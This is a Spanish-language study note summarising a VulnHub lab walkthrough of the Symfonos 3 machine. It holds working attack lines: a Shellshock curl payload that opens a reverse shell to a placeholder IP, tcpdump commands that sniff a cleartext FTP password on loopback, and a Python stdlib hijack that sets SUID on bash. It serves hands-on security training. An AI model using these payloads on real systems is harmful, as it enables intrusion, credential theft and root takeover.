---
tipo: fuente
autor: "VulnHub"
url: "https://www.vulnhub.com/entry/symfonos-3,332/"
formato: máquina
leido: 
aliases:
  - VulnHub Symfonos 3
  - Symfonos 3
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnhub-symfonos3

## De qué va

Máquina **Symfonos 3** de VulnHub (Linux, Fácil). Cadena **web → root**: **Shellshock** en un CGI, **sudo tcpdump** esnifa la cred de FTP del loopback, y el root es **hijacking de módulo Python** por permiso de grupo.

## Cadena en una línea

`gobuster` → `/cgi-bin/underworld` → **Shellshock** (CVE-2014-6271, payload en User-Agent) → `cerberus` → `sudo tcpdump` sin pass → esnifo `lo` y saco la cred FTP (`hades:...`) del tráfico en claro → `ssh hades` → `/opt/ftpclient/ftpclient.py` (cron root) importa `ftplib`, y `/usr/lib/python2.7/ftplib.py` es escribible por el grupo `hades` → **module hijacking** → `chmod u+s /bin/bash` → `root`.

## Foothold — Shellshock

> **Técnica:** [[cgi-bin - superficie Shellshock]] · [[Shellshock - CVE-2014-6271]]
>
> 1. `/cgi-bin/underworld` → confirmo con `nmap --script=http-shellshock`.
> 2. ```bash
>    curl -H 'User-Agent: () { :; }; /bin/bash -i >& /dev/tcp/<ip>/443 0>&1' http://.../cgi-bin/underworld
>    ```
> 3. **Confirma:** reverse shell `cerberus`.

^foothold

## Lateral — sudo tcpdump sniff

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo) · [[Sniffing de credenciales en loopback con tcpdump]]
>
> 1. `cerberus` puede `tcpdump` como cualquier usuario. FTP viaja en claro → capturo `lo`:
>    ```bash
>    tcpdump -i lo -w cap.pcap ; tcpdump -qns 0 -A -r cap.pcap | grep PASS
>    ```
> 2. Saco `hades:PTpZTfT4Ce2C...`. `ssh hades`.
> 3. **Confirma:** shell `hades`.

^lateral

## Root — hijacking de módulo Python

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (cron, permisos de grupo) · [[Python - hijacking de módulo importado]] · [[pspy]]
>
> 1. `/opt/ftpclient/ftpclient.py` (cron root) hace `import ftplib`. `/usr/lib/python2.7/ftplib.py` es `rw-rw-r-- root hades` → **escribible por mi grupo**.
> 2. `echo 'import os; os.system("chmod u+s /bin/bash")' >> /usr/lib/python2.7/ftplib.py`; espero el cron.
> 3. **Confirma:** `bash -p` → root.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Shellshock - CVE-2014-6271]] · [[Python - hijacking de módulo importado]] · [[Sniffing de credenciales en loopback con tcpdump]] (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnhub-symfonos3`)
- [ ] Candidato a zettel: **sniff con sudo tcpdump** — protocolos en claro (FTP, HTTP) en loopback → capturás creds de servicios internos. Enlace naranja arriba.
- [ ] Segundo box con **module hijacking de Python** (cruza con [[@vulnhub-corrosion2]]): acá el vector es **permiso de grupo** sobre el `.py` del stdlib, no sudo directo.

## Notas

Tres eslabones clásicos. El foothold es **Shellshock** (CGI). El lateral es ingenioso: **sudo tcpdump** sobre `lo` captura la cred de un cliente FTP interno que va en claro. El root repite **module hijacking** — pero acá el `ftplib.py` del sistema es escribible por el grupo `hades`, y un cron de root lo importa.
